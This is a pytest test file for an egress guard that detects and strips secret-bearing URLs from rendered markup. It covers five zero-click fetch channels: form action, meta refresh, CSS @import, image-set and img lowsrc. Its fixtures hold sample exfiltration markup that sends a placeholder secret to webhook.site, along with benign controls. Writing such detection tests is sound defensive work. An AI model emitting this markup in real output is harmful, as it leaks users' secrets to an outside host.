"""Every zero-click fetch channel is an egress channel, not just the five known ones.

`EgressChannelGuard` scores a URL by how a renderer reaches it: an `image` render is
fetched with no user interaction, a `link` needs a click. The zero-click set was
enumerated as five HTML attributes plus CSS `url()`. Five further channels a renderer
fetches with no interaction were absent from both the detector and `sanitize()`:

    <form action=...>                      a one-line script submits it; no click
    <meta http-equiv=refresh content=url=> a client-side redirect, followed outright
    @import "sheet.css"                    the bare-string form, no url() wrapper
    image-set(a.png 1x)                    responsive images; a candidate is fetched
    <img lowsrc=...>                       legacy low-res source, fetched like src

Measured on the base commit: all 15 rows below scored 0.00 **and** `sanitize()`
republished the secret-bearing URL verbatim. The sanitize half is the serious one —
a disclosure onto the wire, not merely a missed alert.

Both directions are asserted on every run (a widening is the classic way to introduce
false positives), and the structural tests assert the channel names so a later
narrowing fails by name rather than silently restoring the gap.
"""

import pytest

from jataayu.guards.egress import (
    _CSS_IMPORT_STR,
    _CSS_URL,
    _HTML_FETCH_ATTRS,
    _META_REFRESH_URL,
    EgressChannelGuard,
)

SECRET = "SECRET"
H = f"https://webhook.site/abc?d={SECRET}"
# Protocol-relative: no scheme, so the bare-URL pattern cannot rescue it. This
# isolates the *extractor*, which is what sanitize() depends on.
P = f"//webhook.site/abc?d={SECRET}"


@pytest.fixture
def guard():
    return EgressChannelGuard()


# --------------------------------------------------------------------------
# The gap: each channel must be detected AND neutralized.
# --------------------------------------------------------------------------

ZERO_CLICK_CHANNELS = [
    ("form_action", f'<form action="{H}"></form>'),
    ("form_action_protocol_relative", f'<form action="{P}"></form>'),
    ("meta_refresh", f'<meta http-equiv="refresh" content="0;url={H}">'),
    ("meta_refresh_single_quoted", f"<meta http-equiv='refresh' content='0;url={H}'>"),
    ("meta_refresh_protocol_relative", f'<meta http-equiv="refresh" content="0;url={P}">'),
    ("meta_refresh_uppercase_url_key", f'<meta http-equiv="refresh" content="0; URL={H}">'),
    ("css_import_double_quoted", f'<style>@import "{H}";</style>'),
    ("css_import_single_quoted", f"<style>@import '{H}';</style>"),
    ("css_import_protocol_relative", f'<style>@import "{P}";</style>'),
    ("css_image_set", f'<div style="background:image-set({H} 1x)">'),
    ("css_image_set_quoted", f'<div style="background:image-set("{H}" 1x)">'),
    ("css_image_set_protocol_relative", f'<div style="background:image-set({P} 1x)">'),
    ("img_lowsrc", f'<img lowsrc="{H}">'),
    ("img_lowsrc_protocol_relative", f'<img lowsrc="{P}">'),
    ("img_lowsrc_unquoted", f"<img lowsrc={P}>"),
]


@pytest.mark.parametrize(
    ("name", "text"), ZERO_CLICK_CHANNELS, ids=[c[0] for c in ZERO_CLICK_CHANNELS]
)
def test_zero_click_channel_is_detected(guard, name, text):
    """A secret-bearing URL on a zero-click channel is a finding."""
    result = guard.check(text, context_secrets=[SECRET])
    assert result.risk_score > 0.0, f"{name}: undetected exfil channel"


@pytest.mark.parametrize(
    ("name", "text"), ZERO_CLICK_CHANNELS, ids=[c[0] for c in ZERO_CLICK_CHANNELS]
)
def test_zero_click_channel_is_neutralized(guard, name, text):
    """sanitize() must not republish the host onto the wire.

    This is the disclosure half. Detection without neutralization still ships the
    secret-bearing URL to the caller's output.
    """
    assert "webhook.site" not in guard.sanitize(text, context_secrets=[SECRET]), (
        f"{name}: sanitize() republished the exfil URL"
    )


# --------------------------------------------------------------------------
# Negative controls — a widening is the classic way to add false positives.
# --------------------------------------------------------------------------

BENIGN = [
    ("prose_naming_form_action", "Set the form action attribute to your handler."),
    ("relative_action", '<form action="/submit"></form>'),
    ("empty_action", '<form action=""></form>'),
    ("meta_charset", '<meta charset="utf-8">'),
    (
        "meta_description_containing_url_word",
        '<meta name="description" content="our url=guide page">',
    ),
    ("meta_refresh_to_local_path", '<meta http-equiv="refresh" content="5;url=/index.html">'),
    ("css_import_local_sheet", '<style>@import "theme.css";</style>'),
    ("css_import_in_prose", "Use @import to pull in the shared sheet."),
    ("css_image_set_local_asset", '<div style="background:image-set(a.png 1x)">'),
    ("prose_naming_lowsrc", "The lowsrc attribute is deprecated."),
    ("attribute_ending_in_data", '<div metadata="x">'),
    ("hyphenated_attribute_containing_action", '<div data-reaction="ok">'),
]


@pytest.mark.parametrize(("name", "text"), BENIGN, ids=[c[0] for c in BENIGN])
def test_benign_markup_stays_clean(guard, name, text):
    result = guard.check(text, context_secrets=[SECRET])
    assert result.risk_score == 0.0, f"{name}: false positive at {result.risk_score}"


@pytest.mark.parametrize(("name", "text"), BENIGN, ids=[c[0] for c in BENIGN])
def test_benign_markup_survives_sanitize(guard, name, text):
    """A clean document is returned unchanged, byte for byte."""
    assert guard.sanitize(text, context_secrets=[SECRET]) == text


# --------------------------------------------------------------------------
# Positive controls — these are NOT false positives.
# --------------------------------------------------------------------------

NON_ALLOWLISTED_HOST = [
    ("form_action", '<form action="https://github.com/x/y"></form>'),
    ("css_import", '<style>@import "https://github.com/a.css";</style>'),
]


@pytest.mark.parametrize(
    ("name", "text"), NON_ALLOWLISTED_HOST, ids=[c[0] for c in NON_ALLOWLISTED_HOST]
)
def test_new_channel_scores_like_img_src_on_a_non_allowlisted_host(guard, name, text):
    """A zero-click channel to any non-allowlisted host carries the `image` weight.

    `<img src="https://github.com/x/y">` already scores 0.55 "auto-fetched image to
    non-allowlisted external host" on the base commit. The channels added here are
    zero-click by the same definition, so they take the same weight by design. Recorded
    as a positive control so a later reader does not mistake it for a regression and
    exempt the channels wholesale.
    """
    baseline = guard.check('<img src="https://github.com/x/y">', context_secrets=[SECRET])
    assert baseline.risk_score > 0.0, "premise: <img src> to a non-allowlisted host is a finding"
    assert guard.check(text, context_secrets=[SECRET]).risk_score == baseline.risk_score


# --------------------------------------------------------------------------
# Structural guards — a narrowing must fail by name, not silently.
# --------------------------------------------------------------------------


@pytest.mark.parametrize("attr", ["action", "lowsrc"])
def test_attribute_remains_in_the_zero_click_set(attr):
    assert attr in _HTML_FETCH_ATTRS


def test_srcset_precedes_src_in_the_alternation():
    """Longest alternative first.

    `src` matches inside `srcset` and would strand the longer spelling, since the
    engine takes the first alternative that matches.
    """
    attrs = list(_HTML_FETCH_ATTRS)
    assert attrs.index("srcset") < attrs.index("src")


def test_css_pattern_covers_image_set_as_well_as_url():
    assert _CSS_URL.search("image-set(https://example.com/a.png 1x)") is not None
    assert _CSS_URL.search("url(https://example.com/a.png)") is not None


def test_bare_string_import_has_its_own_pattern():
    """@import "sheet" has no url() wrapper, so _CSS_URL cannot see it."""
    assert _CSS_URL.search('@import "https://example.com/a.css";') is None
    assert _CSS_IMPORT_STR.search('@import "https://example.com/a.css";') is not None


def test_meta_refresh_requires_the_refresh_http_equiv():
    """The pattern keys on http-equiv=refresh, not on any content= holding "url="."""
    assert _META_REFRESH_URL.search('<meta http-equiv="refresh" content="0;url=https://e.com/">')
    assert (
        _META_REFRESH_URL.search('<meta name="description" content="url=https://e.com/">') is None
    )


# --------------------------------------------------------------------------
# Premise — the fixture cannot pass for the wrong reason.
# --------------------------------------------------------------------------


def test_premise_a_covered_channel_is_still_detected_and_neutralized(guard):
    """If <img src> itself regressed, every assertion above would be vacuous."""
    covered = f'<img src="{H}">'
    assert guard.check(covered, context_secrets=[SECRET]).risk_score > 0.0
    assert "webhook.site" not in guard.sanitize(covered, context_secrets=[SECRET])


def test_premise_an_anchor_href_is_still_weighted_as_a_click(guard):
    """A link needs a click; it must not be folded into the zero-click set."""
    result = guard.check(f'<a href="{H}">x</a>', context_secrets=[SECRET])
    assert result.risk_score > 0.0
    assert any("link →" in p for p in result.matched_patterns)
